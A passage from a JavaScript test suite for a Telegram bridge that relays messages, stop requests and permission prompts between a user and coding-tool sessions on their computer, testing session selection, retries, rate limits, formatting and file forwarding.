    tg.says(ADA, null, { photo: [{ file_id: "x", width: 1, height: 1 }] });
    await tg.wait(ADA, /^Only text can be passed on\.$/, 0);
    tg.says(ADA, "/start");
    await tg.wait(ADA, /^Write in a session's thread/, 0);
    // One session alone is asked about as well: they may have meant one that is over, and read its answers in the same place.
    x.core.turnOff("borea");
    await until(() => x.chat.threads.size === 1, "the end of the other one");
    tg.says(ADA, "And now?");
    assert.deepEqual(buttons(await asks(0)), ["atlas"]);
    x.core.turnOff("atlas");
    await until(() => !x.chat.threads.size, "the end of both");
    tg.says(ADA, "Anybody?");
    await tg.wait(ADA, /^No session is shared here right now\./, 0);
    assert.deepEqual([s.messages().length, other.messages().length], [3, 1]);
  });

  for (const topics of [true, false]) {
    test(`a request that fails doesn't take with it what somebody wrote, ${topics ? "outside of any thread" : "where there are no threads"}`, async (t) => {
      const x = await setUp(t, { telegram: { topics } }), { tg, lines } = x, s = await x.session(), asks = () => tg.find(ADA, /^Which session/, 0);
      await x.session("borea");
      for (const [i, how] of ["cut", [502, "Bad Gateway"]].entries()) {
        tg.fault("sendMessage", how, 3);
        tg.says(ADA, `Go on ${i}`);
        tg.presses(ADA, await until(asks, "the question"), "atlas");
        await until(() => s.messages().length === i + 1 && !asks(), "the message, and the word that it's passed on");
        // Nor what the bot has to say.
        tg.fault("sendMessage", how, 3);
        tg.says(ADA, "Long ago", { date: Math.floor(tg.now() / 1000) - 3600 });
        await until(() => tg.bots(ADA, 0).filter((m) => /^Your computer was away when you wrote this/.test(m.text)).length === i + 1, "a word about that");
      }
      assert.deepEqual([s.messages(), lines], [["Go on 0", "Go on 1"], []]);
    });
  }

  test("what the bot has to say is tried again for about a minute, but not once Telegram has turned it down, and not after a stop", async (t) => {
    const x = await shared(t), { tg, topic, service, lines } = x, sent = () => tg.calls.filter((c) => c.method === "sendMessage"), picture = () => tg.says(ADA, null, { topic, photo: [] });
    x.chat.ms.say = [10, 20]; // when the bridge would try it once more
    for (const [how, times] of [["cut", 7], [[400, "Bad Request: message text is empty"], 1]]) {
      const n = sent().length;
      tg.fault("sendMessage", how, times);
      picture();
      await until(() => lines.length, "it to give up");
      await sleep(100);
      assert.deepEqual([lines.splice(0), sent().length - n], [["telegram: couldn't answer"], times]);
      const pauses = sent().slice(n).map((c, i, all) => (i ? c.at - all[i - 1].at : 0));
      assert.ok(pauses.every((ms, i) => !i || ms > 0.9 * FAST.again * 2 ** (i - 1)), `each pause is twice as long: ${pauses}`);
    }
    // It is there, but this computer hasn't heard so yet.
    tg.fault("sendMessage", "late");
    picture();
    await x.last(/^Only text/);
    service.stop();
    service.start();
    await sleep(200);
    assert.equal(x.seen().length, 1);
  });

  test("a question that is there twice, because Telegram's answer got lost, is answered once", async (t) => {
    const x = await shared(t), { tg, s } = x, other = await x.session("borea");
    tg.fault("sendMessage", "lost");
    tg.says(ADA, "Go on");
    const [one, two] = await until(() => { const all = tg.bots(ADA, 0); return all.length === 2 && all; }, "both");
    assert.equal(look(one), look(two));
    for (const [q, name] of [[two, "atlas"], [one, "borea"]]) {
      await answered(tg.presses(ADA, q, name));
      await until(() => q.text === "Passed on to atlas." && !q.reply_markup, "what became of it, on this one, too");
    }
    assert.deepEqual([s.messages(), other.messages()], [["Go on"], []]);
  });

  test("which session that was for can be said later, but not too late, and not after a restart", async (t) => {
    const x = await shared(t), { tg, s, service, dir } = x;
    tg.says(ADA, "Take your time");
    const one = await whichOne(x);
    tg.later(20 * 60e3); // they do, too
    await service.telegram.call("getMe"); // nor does it take that for a clock that is wrong
    await until(() => tg.waiting && !tg.queue.length, "a request for news");
    service.stop();
    tg.presses(ADA, one, "atlas");
    tg.later(10 * 60e3);
    service.start();
    await tg.wait(ADA, AWAY, 0);
    assert.deepEqual([s.messages(), buttons(one)], [[], ["atlas"]], "the computer was away, and the question is still open");
    await until(() => tg.now() - service.since < 9000, "it to be sure that nothing else was waiting");
    tg.presses(ADA, one, "atlas");
    await until(() => s.messages().length, "the message");
    assert.deepEqual(s.messages(), ["Take your time"]);
    // What counts is when they said which one, and not when they wrote it.
    const date = Math.floor((tg.now() - 58.4e3) / 1000);
    tg.says(ADA, "A minute ago", { date });
    const old = await whichOne(x);
    await until(() => tg.now() - date * 1000 > 60.6e3, "a minute to be over"); // also by a clock that is known to half a second
    tg.presses(ADA, old, "atlas");
    await until(() => s.messages()[1] === "A minute ago", "that message, too");

    tg.says(ADA, "Before the restart");
    const two = await whichOne(x);
    x.chat.stop();
    const y = await setUp(t, { tg, dir }), again = await y.session();
    await y.on();
    assert.equal((await alerts(tg.presses(ADA, two, "atlas"))).text, "That request isn't open here any more.");
    tg.says(ADA, "And after it");
    const three = await whichOne(x);
    tg.presses(ADA, three, "atlas");
    await until(() => again.messages().length, "a message after that");
    assert.deepEqual([s.messages().length, again.messages()], [2, ["And after it"]]);
  });

  test("each of two people is asked about the sessions in their own chat", async (t) => {
    const x = await setUp(t, { known: [ADA, EVE] }), { tg } = x, s = await x.session();
    await until(() => x.service.refs().length === 2, "a thread for each of them");
    tg.says(EVE, "Mine?");
    const q = await tg.wait(EVE, /^Which session/, 0);
    assert.deepEqual(buttons(q), ["atlas"]);
    await answered(tg.presses(EVE, q, "atlas"));
    assert.deepEqual([s.messages(), tg.bots(ADA, 0)], [["Mine?"], []]);
  });

  test("nobody is asked which session it was for once there is none, or nobody to ask", async (t) => {
    const x = await shared(t, { ms: { burst: 300 } }), { tg, service } = x;
    tg.says(ADA, "Too late?");
    await until(() => service.heard.size, "it to wait for more");
    x.core.turnOff("atlas");
    await tg.wait(ADA, /^No session is shared here right now\./, 0);
    await x.session("borea");
    tg.says(ADA, "Hello?");
    await until(() => service.heard.size, "it to wait for more");
    service.stop();
    await sleep(400);
    assert.deepEqual([tg.bots(ADA, 0).length, service.unsent.size, x.lines.filter((l) => /couldn't/.test(l))], [1, 0, []]);
  });

  test("words written outside of any thread can answer the one question that a session has, but fill in no form, and never allow anything", async (t) => {
    const x = await shared(t), { tg, s } = x, a = s.question(checks), one = await asked(x);
    tg.presses(ADA, one, "☐ Lint");
    await until(() => buttons(one)[1] === "☑ Lint", "the tick");
    tg.says(ADA, "and the links");
    tg.presses(ADA, await whichOne(x), "atlas");
    assert.deepEqual((await a.result).answers, { "What to check?": "Lint, and the links" });
    // Of several questions, it isn't clear which one they are for.
    const b = s.question(colour, checks), form = await asked(x);
    tg.says(ADA, "Green");
    const green = await whichOne(x);
    tg.presses(ADA, green, "atlas");
    await until(() => green.text === "The form is still open, so what you wrote wasn't passed on. Answer its questions first.", "the word that it isn't passed on");
    assert.deepEqual([s.messages(), /Question 1/.test(form.text)], [[], true]);
    tg.presses(ADA, form, "Answer at the computer");
    assert.equal(await b.result, null);
    const c = s.asks({});
    await asked(x);
    tg.says(ADA, "yes");
    const yes = await whichOne(x);
    tg.presses(ADA, yes, "atlas");
    await until(() => /^Nothing was done: a yes or no in words doesn't count here\. Use the buttons/.test(yes.text), "the word about buttons");
    assert.deepEqual([c.done, s.messages().length], [false, 0]);
    tg.says(ADA, "Only the docs");
    const docs = await whichOne(x);
    tg.presses(ADA, docs, "atlas");
    assert.deepEqual(await c.result, { how: "denied" }, "what to do instead, though, is that also from here");
    await until(() => docs.text === "Passed on to atlas.", "the word that it's passed on");
    assert.equal(s.messages().at(-1), "Only the docs");
  });

  test("words written outside of any thread before a session had a question don't answer it", async (t) => {
    const x = await shared(t, DAEMON), { tg, s } = x;
    tg.says(ADA, "Look at the parser, too");
    const which = await tg.wait(ADA, /^Which session/, 0), a = s.question(colour);
    await asked(x);
    await sleep(1000);
    tg.presses(ADA, which, "atlas");
    await until(() => which.text === "Passed on as a message. The question is still open.", "the word that it's passed on");
    assert.deepEqual([s.messages(), a.done], [["Look at the parser, too"], false]);
    await sleep(1200);
    tg.says(ADA, "Green");
    tg.presses(ADA, await tg.wait(ADA, /^Which session/, 0), "atlas");
    assert.deepEqual((await a.result).answers, { "Which colour?": "Green" });
  });

  for (const [what, q, tick] of [["a question", [colour]], ["one with several answers", [checks], "☐ Types"], ["a form", [colour, checks]]]) {
    const still = `Passed on as a message. The ${q[1] ? "form" : "question"} is still open.`;
    test(`several messages at once outside of any thread, which can be a long text in parts, don't answer ${what}`, async (t) => {
      const x = await shared(t, DAEMON), { tg, s } = x, a = s.question(...q), one = await asked(x);
      if (tick) await answered(tg.presses(ADA, one, tick));
      await sleep(2200);
      for (const n of [1, 2, 3]) tg.says(ADA, `Part ${n}`);
      const which = await tg.wait(ADA, /^Which session are these 3 messages for/, 0);
      tg.presses(ADA, which, "atlas");
      await until(() => !/^Which/.test(which.text), "what became of them");
      assert.deepEqual([which.text, s.messages(), a.done, /Question 2/.test(one.text)], [still, ["Part 1", "Part 2", "Part 3"], false, false]);
    });

    test(`words written outside of any thread don't answer ${what} that came after them, however long they take to say which session it's for`, async (t) => {
      const x = await shared(t, { ...DAEMON, ms: { late: 4000 } }), { tg, s } = x;
      tg.says(ADA, "Look at the parser, too");
      const which = await tg.wait(ADA, /^Which session/, 0), a = s.question(...q), one = await asked(x);
      if (tick) await answered(tg.presses(ADA, one, tick));
      await sleep(3000);
      tg.says(EVE, "/start"); // or a button that is pressed after so long would be late itself
      await sleep(2200);
      tg.presses(ADA, which, "atlas");
      await until(() => which.text === still, "the word that it's passed on");
      assert.deepEqual([s.messages(), a.done], [["Look at the parser, too"], false]);
    });
  }

  test("sessions with long names or the same have numbers to choose by, and too many are none to choose from", async (t) => {
    const x = await setUp(t), { tg, service } = x, long = "A session whose name is longer than a button";
    await x.session("atlas", { title: "Fix login" });
    const two = await x.session("borea", { title: "Fix login" });
    tg.says(ADA, "Which?");
    const one = await whichOne(x);
    assert.deepEqual([look(one), buttons(one)], ["*Which session is that for?*\n\n1. *Fix login* in `/work/atlas`\n2. *Fix login* in `/work/borea`\n\nWhat you write in a session's thread goes straight there.", ["1 | 2"]]);
    tg.presses(ADA, one, "2");
    await until(() => two.messages().length, "the message");
    await x.session("gamma", { title: long, cwd: `/work/${"deep/".repeat(30)}` });
    tg.says(ADA, "And now?");
    const more = await whichOne(x);
    assert.match(look(more), /\n3\. \*A session whose name is longer than a button\* in `…[^`]{39}`\n/);
    assert.deepEqual([buttons(more), taps(more)], [["1 | 2 | 3"], []]);
    const { refs } = service;
    service.refs = () => [...refs(), ...Array.from({ length: 18 }, (_, i) => `${ADA.id}:${i + 1}:${i + 1}`)];
    tg.says(ADA, "And now?");
    await tg.wait(ADA, /^Write in a session's thread, so that it's clear which one you mean\.$/, 0);
  });

  test("a topic that was made, but nobody heard so, is the one that is used", async (t) => {
    const x = await setUp(t), { tg } = x;
    tg.fault("createForumTopic", "lost");
    const one = x.session();
    await until(() => x.lines.some((l) => /couldn't post/.test(l)), "the loss");
    const other = x.session("atlas2", { title: "atlas" }); // at the same time, and with the same name
    x.again();
    const topics = [(await one).topic(), (await other).topic()];
    assert.deepEqual([[...tg.chats.get(ADA.id).topics.keys()].sort(), x.service.spare.size], [topics.sort(), 0], "two sessions, and two topics");
    // One that was made long ago isn't: it may be a session's that is over.
    const m = { message_id: 90, from: BOT, chat: { id: ADA.id, type: "private" }, date: Math.floor(tg.now() / 1000) - 7200, message_thread_id: 90, is_topic_message: true };
    tg.news("message", { ...m, forum_topic_created: { name: "borea", icon_color: 16766590 } });
    await until(() => tg.waiting && !tg.queue.length, "it to be taken");
    await x.session("borea");
    assert.equal(x.lines.length, 1);
  });

  // ---- what the session is doing

  test("while it works the bot is typing, and the session's first message has a Stop button", async (t) => {
    const x = await shared(t), { tg, s, topic } = x, head = s.head();
    s.works();
    await until(() => tg.typing(ADA, topic), "it to type");
    await until(() => buttons(head)[0] === "Stop", "a Stop button");
    assert.deepEqual([look(head), buttons(head).length], ["*atlas*\nExample Tool in `/work/atlas`\n*Working*\n\nWhat you write in this thread goes to the session.", 1]);
    s.tool();
    const n = tg.count("sendChatAction");
    await until(() => tg.count("sendChatAction") > n + 2 && tg.typing(ADA, topic), "it to go on: Telegram shows that for five seconds");
    assert.deepEqual([tg.typing(ADA, 0), x.seen()], [false, []], "in its thread, and without another word");
    const stop = await alerts(tg.presses(ADA, head, "Stop"));
    assert.match(stop.text, /^(?:Stopping\.|Example stops before its next step\.)$/);
    assert.deepEqual([stop.show_alert, s.got.filter((m) => m.t === "stop").length], [false, 1], "in a line that goes away by itself");
    s.says("Stopped it.");
    s.done();
    await x.last(/Stopped it/);
    await until(() => !head.reply_markup && !tg.typing(ADA, topic), "both to be gone");
    const all = tg.count("sendChatAction");
    await sleep(3 * FAST.typing);
    assert.deepEqual([tg.count("sendChatAction"), x.seen()], [all, ["Stopped it."]]);
    tg.says(ADA, "/stop@slash_rc_example_bot", { topic });
    await x.last(/^Example isn't working right now\.$/);
    assert.equal((await alerts(tg.presses(ADA, head, "", { data: "stop" }))).text, "Example isn't working right now.");
  });

  for (const topics of [true, false]) {
    test(`Stop finds its session also when Telegram sends only the message's number, ${topics ? "with threads" : "and without threads"}`, async (t) => {
      const x = await setUp(t, { telegram: { topics } }), { tg } = x, all = [await x.session("borea"), await x.session()], [other, s] = all, chat = { id: ADA.id, type: "private" };
      for (const one of all) one.works();
      await until(() => buttons(s.head())[0] === "Stop", "the button");
      const stop = () => tg.presses(ADA, { chat, message_id: s.head().message_id, date: 0 }, "", { data: "stop" });
      assert.match((await alerts(stop())).text, /^(Stopping|Example stops before its next step)\.$/);
      assert.deepEqual(all.map((one) => one.got.some((m) => m.t === "stop")), [false, true]);
      // What doesn't get to the button is said in the session's thread.
      tg.fault("answerCallbackQuery", [400, "Bad Request: query is too old"]);
      stop();
      await tg.wait(ADA, /^(Stopping|Example stops before its next step)\.$/, s.topic());
    });
  }

  test("that takes one request every few seconds, however many steps there are", async (t) => {
    const x = await shared(t, { ms: { typing: 5000 } }), { tg, s, service } = x, { status } = service, told = [];
    service.status = function (ref, text) { told.push(text); return status.call(this, ref, text); };
    s.works();
    for (const n of [0, 1, 2]) {
      await until(() => new RegExp(n ? `${n} step` : "^Working$").test(told.at(-1)), "the bridge to say so");
      s.tool();
    }
    assert.equal(tg.count("sendChatAction"), 1);
  });

  for (const [what, how, tries] of [["turns that down", [400, "Bad Request: method is not available"], 1], ["asks to wait", [429, "Too Many Requests: retry after 15", { parameters: { retry_after: 15 } }], 2], ["isn't there for a moment", "cut", 2]]) {
    test(`when Telegram ${what} as it is to say so, everything else goes on`, async (t) => {
      const x = await shared(t), { tg, s, topic } = x, calls = () => tg.calls.filter((c) => c.method === "sendChatAction");
      tg.fault("sendChatAction", how);
      s.works();
      s.typed("Go on");
      await x.last(/Go on/);
      if (tries > 1) {
        await until(() => tg.typing(ADA, topic), "it to work after all");
        assert.ok(calls()[1].at - calls()[0].at > (how[0] === 429 ? 280 : 60), "not before it may");
      } else {
        await sleep(3 * FAST.typing);
        assert.equal(calls().length, 1, "once is enough");
        s.done();
        await until(() => /Ready/.test(s.head().text), "the end of that");
        s.works();
        await until(() => tg.typing(ADA, topic), "another try when it works again");
      }
      assert.deepEqual([x.seen().length, x.lines], [1, []]);
    });
  }

  test("the first message says what the session is doing, and in the end that it is over", async (t) => {
    const x = await shared(t), { tg, core, s, topic } = x, head = s.head(), state = (what) => until(() => what.test(look(head)), `${what}, not ${look(head)}`);
    s.works();
    await state(/\*Working\*/);
    const a = s.asks({});
    await state(/\*Needs you\*/);
    tg.presses(ADA, await asked(x), "Answer at the computer");
    assert.equal(await a.result, null);
    await state(/\*Asking at the computer\*/);
    core.update?.(s.s, { title: "atlas, part 2" });
    s.s.title = "atlas, part 2";
    core.changed?.(s.s);
    s.done();
    await state(/\*Ready\*/);
    const edits = head.edits;
    core.turnOff("atlas");
    await until(() => !x.chat.threads.size, "the thread to close");
    assert.match(look(head), /^\*atlas.*\*\nExample Tool in `\/work\/atlas`\n\*Not shared any more\*: .+\.\n\nWhat you write here goes nowhere now\. `\/delete` removes this thread: at once if another session is still shared, otherwise when you next share one\.$/);
    await until(() => /^Ended: atlas/.test(tg.chats.get(ADA.id).topics.get(topic).name), "the topic's name");
    assert.ok(head.edits <= edits + 2);
    tg.says(ADA, "Hello?", { topic });
    await tg.wait(ADA, /^No session is shared here right now\. \/slash-rc telegram in a session on your computer does that\.$/, topic);
  });

  test("a thread can be deleted when its session is over", async (t) => {
    const x = await shared(t), { tg, core, s, topic } = x, topics = tg.chats.get(ADA.id).topics, other = await x.session("borea");
    tg.says(ADA, "/delete", { topic });
    await x.last(/^This session is still shared\. Its thread can be deleted once it isn't\.$/);
    tg.says(ADA, "/delete");
    await tg.wait(ADA, /^Send that in the thread that is to go\.$/, 0);
    core.turnOff("atlas");
    await until(() => /^Ended/.test(topics.get(topic).name), "the end");
    tg.says(EVE, "/delete");
    await tg.wait(EVE, /only talks/);
    assert.ok(topics.has(topic));
    tg.fault("deleteForumTopic", [500, "Internal Server Error"]);
    tg.says(ADA, "/delete@slash_rc_example_bot", { topic });
    await until(() => !topics.has(topic), "it to go");
    tg.says(ADA, "/delete", { topic }); // it's gone already
    await sleep(60);
    assert.deepEqual([[...topics.keys()], s.messages(), other.messages(), x.lines.filter((l) => /couldn't/.test(l))], [[other.topic()], [], [], []]);
  });

  test("the thread of the last session can be deleted as well: that happens when the next one is shared", async (t) => {
    const x = await shared(t), { tg, chat, topic } = x, { topics } = tg.chats.get(ADA.id);
    x.core.turnOff("atlas");
    await until(() => chat.state === "off", "it to ask for no more news", 8000);
    tg.says(ADA, "/delete", { topic });
    tg.later(5 * HOUR);
    const next = await x.session("borea");
    await until(() => !topics.has(topic), "the thread to go");
    await sleep(100);
    assert.deepEqual([[...topics.keys()], tg.bots(ADA).length], [[next.topic()], 1], "and there's nothing to say about it");
  });

  test("when a session ends, what nobody took is named first, and then the thread is closed", async (t) => {
    const x = await shared(t), { tg, core, s, topic } = x;
    s.works();
    s.s.driver.link = null; // nobody is there to take it
    tg.says(ADA, "Look at main.rs, too", { topic });
    await sleep(60);
    const a = s.asks({}), one = await asked(x);
    core.turnOff("atlas");
    await until(() => !x.chat.threads.size && /Not shared any more/.test(look(s.head())), "the thread to close");
    await until(() => !one.reply_markup, "the prompt to close");
    assert.equal(look(one), "*A request*\n*Remote control was turned off*");
    assert.equal(a.done, true);
  });

  test("a message that is gone can't be changed, and that is no trouble", async (t) => {
    const x = await shared(t), { tg, s, topic, lines } = x, a = s.asks({}), one = await asked(x);
    tg.chats.get(ADA.id).messages.delete(one.message_id);
    tg.presses(ADA, one, "Allow once");
    assert.deepEqual(await a.result, { how: "allowed" });
    s.says("Went well.");
    s.done();
    await x.last(/Went well/);
    await until(() => lines.includes("telegram: a message that was to be changed isn't there any more"), "the word for that");
    assert.ok(!lines.some((l) => /couldn't/.test(l)));
    assert.equal(s.topic(), topic);
  });

  // ---- limits

  test("it waits for as long as Telegram tells it to, and nothing is lost", async (t) => {
    const x = await shared(t), { tg, s } = x;
    tg.slowDown("sendMessage", 15); // of its seconds: 300 ms
    s.works();
    s.typed("One");
    await until(() => tg.calls.some((c) => c.how === 429), "the word to wait");
    x.service.edit(s.ref(), s.ref(), { kind: "session", title: "atlas", tool: "Example Tool", state: "Working" }); // whatever else there is waits, too
    tg.says(ADA, null, { topic: x.topic, sticker: {} });
    s.says("Two");
    s.done();
    await x.last(/Two/);
    const sent = tg.calls.filter((c) => c.method === "sendMessage"), at = sent.findIndex((c) => c.how === 429);
    assert.ok(sent[at + 1].at - sent[at].at >= 295, "nothing is sent before");
    assert.deepEqual(x.seen().sort(), ["*Typed at the computer*\n»One«", "Only text can be passed on.", "Two"]);
    // An answer to a person is tried again by the module itself.
    tg.slowDown("sendMessage", 1, 2);
    tg.says(ADA, "/delete", { topic: x.topic });
    await x.last(/^This session is still shared/);
  });

  test("when several things wait for their turn, what a person is waiting for goes first", async (t) => {
    const x = await setUp(t, { ms: { pace: 70 } }), { tg, service } = x, s = await x.session(), ref = s.ref(), old = await service.post(ref, { kind: "text", from: "note", text: "A request" });
    await sleep(300);
    const before = tg.all(ADA).length, card = (text) => ({ kind: "text", from: "note", text });
    const all = [1, 2, 3, 4, 5].map((n) => service.post(ref, card(`text ${n}`)));
    service.edit(ref, ref, { kind: "session", title: "atlas", tool: "Example Tool", state: "Working" });
    all.push(service.post(ref, asks("Allow it?", "aaaaaaaaaaaa")), service.reply(ADA.id, s.topic(), "an answer"));
    await service.edit(ref, old, { kind: "done", title: "A request", what: "", how: "Denied", good: false });
    assert.ok(tg.find(ADA, /Denied/) && tg.all(ADA).length - before <= 4, "a request that is over loses its buttons first");
    await Promise.all(all);
    await until(() => /Working/.test(s.head().text), "the first message to be changed");
    const got = tg.all(ADA).slice(before).map((m) => m.text.split("\n")[0]);
    assert.deepEqual([...got.splice(0, 3).sort(), ...got], ["text 1", "text 2", "text 3", "an answer", "Allow it?", "text 4", "text 5"], "three at once, which can pass each other on the way, and then one after the other");
    assert.ok(tg.calls.findLastIndex((c) => c.method === "editMessageText") > tg.calls.findLastIndex((c) => c.method === "sendMessage"));
  });

  test("what isn't urgent doesn't use up what may be sent at once", async (t) => {
    const x = await setUp(t, { ms: { pace: 300 } }), { tg, service } = x, all = [await x.session(), await x.session("borea")], grows = (text) => ({ kind: "text", from: "tool", text });
    const id = await service.post(all[1].ref(), grows("So far"));
    await sleep(1000);
    const n = tg.calls.filter((c) => /^(send|edit)/.test(c.method)).length;
    for (const s of all) service.edit(s.ref(), s.ref(), { kind: "session", title: "Another", tool: "Example Tool", state: "Working" });
    const grown = service.edit(all[1].ref(), id, grows("So far, and on"));
    await sleep(20);
    await service.post(all[0].ref(), { kind: "text", from: "note", text: "now" });
    assert.deepEqual(tg.calls.filter((c) => /^(send|edit)/.test(c.method)).slice(n).map((c) => c.method), ["editMessageText", "sendMessage"]);
    await grown;
  });

  test("an answer that keeps growing never goes before something new", async (t) => {
    // The bridge passes changes on several times in the time between two messages, as it does in truth.
    const x = await shared(t, { ms: { pace: 300 } }), { tg, s } = x, b = await x.session("borea");
    let n = 0, on = true;
    const grow = () => s.says(`${++n} words so far`, "a1");
    grow();
    s.done();
    const one = await x.last(/so far/), growing = (async () => { for (; on; await sleep(5)) grow(); })();
    try {
      await until(() => one.edits > 3, "some changes");
      b.asks({});
      await asked(x, b.topic());
      b.typed("And then this");
      await tg.wait(ADA, /And then this/, b.topic());
    } finally {
      on = false;
      await growing;
    }
    await until(() => one.text === `${n} words so far`, "the last change");
  });

  test("of two changes to a message, the later one stays", async (t) => {
    const x = await shared(t), { tg, s, service } = x, card = (state) => ({ kind: "session", title: "atlas", tool: "Example Tool", state });
    await until(() => tg.waiting, "a request for news");
    tg.fault("editMessageText", "late");
    const n = tg.count("editMessageText");
    service.edit(s.ref(), s.ref(), card("Working"));
    await until(() => tg.count("editMessageText") > n, "the first change to be on its way");
    service.edit(s.ref(), s.ref(), card("Needs you"));
    await until(() => /Needs you/.test(s.head().text), "the second");
    // And nothing that was still to be changed comes after the last word.
    tg.fault("editMessageText", "late");
    service.edit(s.ref(), s.ref(), card("Ready"));
    await until(() => tg.count("editMessageText") === n + 3, "the third change to be on its way");
    service.edit(s.ref(), s.ref(), card("Working"));
    await service.edit(s.ref(), s.ref(), { ...card("Not shared any more"), over: "gone" });
    await sleep(100);
    assert.match(s.head().text, /Not shared any more/);
  });

  test("a button is let go in time, whatever becomes of the press, and what doesn't fit there goes into the chat", async (t) => {
    const x = await shared(t), { tg, s, service } = x, story = "A long story. ".repeat(20).trim();
    s.asks({});
    const one = await asked(x);
    service.on = { ...service.on, press: (e) => e.reply(story) };
    await answered(tg.presses(ADA, one, "Deny"));
    await x.last(/^A long story/);
    service.on = { ...service.on, press: () => new Promise(() => {}) };
    await answered(tg.presses(ADA, one, "Deny"));
    service.on = { ...service.on, press: () => { throw new Error("no"); } };
    tg.presses(ADA, one, "Deny");
    await until(() => x.lines.includes("telegram: couldn't take in what came (Error)"), "the word that something went wrong");
    tg.says(ADA, null, { topic: x.topic, voice: {} });
    await x.last(/^Only text/);
  });

  test("a message that Telegram won't have is replaced by a line, and doesn't hold up the rest", async (t) => {
    const x = await shared(t), { tg, s } = x;
    tg.fault("sendMessage", [400, "Bad Request: ENTITIES_TOO_LONG"]);
    s.typed("Fine");
    s.says("Here it is.");
    s.done();
    await x.last(/Here it is/);
    assert.deepEqual([x.seen(), x.lines.filter((l) => /turned down/.test(l))], [["Something can't be shown here. It's in slash-rc on your phone and at the computer.", "Here it is."], ["telegram: a message was turned down (BAD_ENTITIES)"]]);
    tg.fault("sendMessage", [400, "Bad Request: BUTTON_DATA_INVALID"]);
    s.asks({});
    await x.last(/^Example needs you, for something that can't be shown here\./);
    // Nobody can fill in a form that they don't see.
    tg.fault("sendMessage", [400, "Bad Request: BUTTON_DATA_INVALID"]);
    s.question(colour, checks);
    await until(() => x.seen().filter((m) => /^Example needs you/.test(m)).length === 2, "the second line");
    tg.says(ADA, "What is it?", { topic: x.topic });
    await until(() => s.messages().length, "the message");
  });

  test("a bot that was blocked, or whose chat is gone, goes on once it isn't any more", async (t) => {
    const x = await shared(t), { tg, s } = x, chat = tg.chats.get(ADA.id), says = async (text, code) => {
      s.says(text);
      s.done();
      await until(() => x.lines.some((l) => l.includes(`couldn't post (${code})`)), "the word");
    };
    chat.blocked = true;
    await says("Are you there?", "BLOCKED");
    chat.blocked = false;
    x.again();
    await x.last(/Are you there/);
    tg.chats.delete(ADA.id);
    await says("And now?", "NO_CHAT");
    tg.chats.set(ADA.id, chat);
    x.again();
    await x.last(/And now/);
    assert.deepEqual([s.topic(), x.seen()], [x.topic, ["Are you there?", "And now?"]]);
  });

  // ---- words, both ways

  test("a long answer comes in pieces that make one sound, and no address in it is fetched", async (t) => {
    const x = await shared(t), { tg, s, topic } = x, text = Array.from({ length: 300 }, (_, i) => `Line ${i} of [a list](https://docs.example.org/${i}) with \`code\`.`).join("\n\n");
    s.says(text);
    s.done();
    await x.last(/Line 299/);
    const all = tg.bots(ADA, topic).slice(1);
    assert.ok(all.length > 4 && all.every((m) => m.text.length <= 4096 && m.entities.length <= 100));
    assert.deepEqual(all.map((m) => m.silent), [false, ...all.slice(1).map(() => true)]);
    assert.equal(all.map((m) => m.text).join("\n").match(/Line \d+/g).length, 300);
  });

  test("what somebody writes arrives as they wrote it", async (t) => {
    const x = await shared(t), { tg, s, topic } = x, says = async (text, more) => { const n = s.messages().length; tg.says(ADA, text, { topic, ...more }); await until(() => s.messages().length > n, text); return s.messages().at(-1); };
    assert.equal(await says("  *as* `is` <b> &amp; 👩‍💻\n\t/compact "), "*as* `is` <b> &amp; 👩‍💻\n\t/compact");
    assert.equal(await says("See this and example.org", { entities: [{ type: "text_link", offset: 4, length: 4, url: "https://example.org/a?b=c" }, { type: "bold", offset: 0, length: 3 }, { type: "url", offset: 13, length: 11 }] }), "See this (https://example.org/a?b=c) and example.org");
    assert.equal(await says("Why?", { quote: { text: "All 12\npass", position: 0, is_manual: true } }), "> All 12\n> pass\n\nWhy?");
    assert.equal(await says("Why?", { quote: { text: "All 12", position: 0 } }), "Why?");
    assert.equal(await says("Look", { forward_origin: { type: "user", sender_user: EVE, date: 1 } }), "Look");
    const rich = { blocks: [
      { type: "heading", size: 2, text: "Plan" }, { type: "paragraph", text: ["Fix ", { type: "bold", text: "all" }, " in ", { type: "code", text: "a.sh" }, ", see ", { type: "url", text: "this", url: "https://example.org/x" }, " ", { type: "custom_emoji", custom_emoji_id: "1", alternative_text: "🙂" }] },
      { type: "list", items: [{ label: "1.", blocks: [{ type: "paragraph", text: "one" }] }, { label: "2.", has_checkbox: true, is_checked: true, blocks: [{ type: "paragraph", text: "two\nlines" }] }] },
      { type: "pre", language: "js", text: "let a;" }, { type: "divider" }, { type: "blockquote", blocks: [{ type: "paragraph", text: "said" }] },
      { type: "table", cells: [[{ text: "a" }, { text: "b" }], [{ text: "1" }, {}]] }, { type: "details", summary: "More", blocks: [{ type: "mathematical_expression", expression: "x^2" }] }, { type: "anchor", name: "a" }, { type: "pullquote", text: "so" }, { type: "footer", text: "end" },
    ] };
    assert.equal(await says(null, { rich_message: rich }), "## Plan\n\nFix all in `a.sh`, see this (https://example.org/x) 🙂\n\n1. one\n2. [x] two\n   lines\n\n```js\nlet a;\n```\n\n---\n\n> said\n\n| a | b |\n| 1 |  |\n\nMore\n\nx^2\n\n> so\n\nend");

    // What isn't only text isn't passed on, and that is said once.
    const n = s.messages().length, told = () => tg.bots(ADA, topic).filter((m) => m.text === "Only text can be passed on.").length;
    for (const more of [{ photo: [], caption: "look at this" }, { rich_message: { blocks: [{ type: "photo", photo: [] }, { type: "paragraph", text: "this" }] } }, { voice: {} }]) tg.says(ADA, null, { topic, ...more });
    tg.says(ADA, "from another bot", { topic, via_bot: { id: 9, is_bot: true, first_name: "Other" } });
    for (const i of [1, 2, 3]) tg.says(ADA, null, { topic, document: {}, media_group_id: "77", ...(i === 1 ? { caption: "three" } : {}) });
    await until(() => told() === 5, "five answers");
    await sleep(60);
    assert.deepEqual([told(), s.messages().length], [5, n]);
  });

  // ---- pictures, films and files

  test("what a tool sends is there to look at: pictures, films, files, several as one album, and a page as a link", async (t) => {
    const x = await shared(t, { sid: "borea" }), { tg, s, dir, topic } = x, sums = [], file = (name, bytes) => { fs.writeFileSync(`${dir}/${name}`, bytes); sums.push(crypto.createHash("sha256").update(bytes).digest("hex")); return `${dir}/${name}`; };
    const things = (n) => until(() => tg.things(ADA, topic).length === n && tg.things(ADA, topic), `${n} of them; there are: ${tg.things(ADA, topic)}`), all = () => tg.all(ADA, topic).filter((m) => m.sum);
    s.shows([file("home.png", png(60, 90))], { text: "Home, with *stars* and a.b.example.org" });
    await things(1);
    s.shows([file("walk.mp4", film(320, 240))]);
    await things(2);
    s.shows([file("report \"1\".pdf", Buffer.from("%PDF-1.7 a report"))], { text: "The report" });
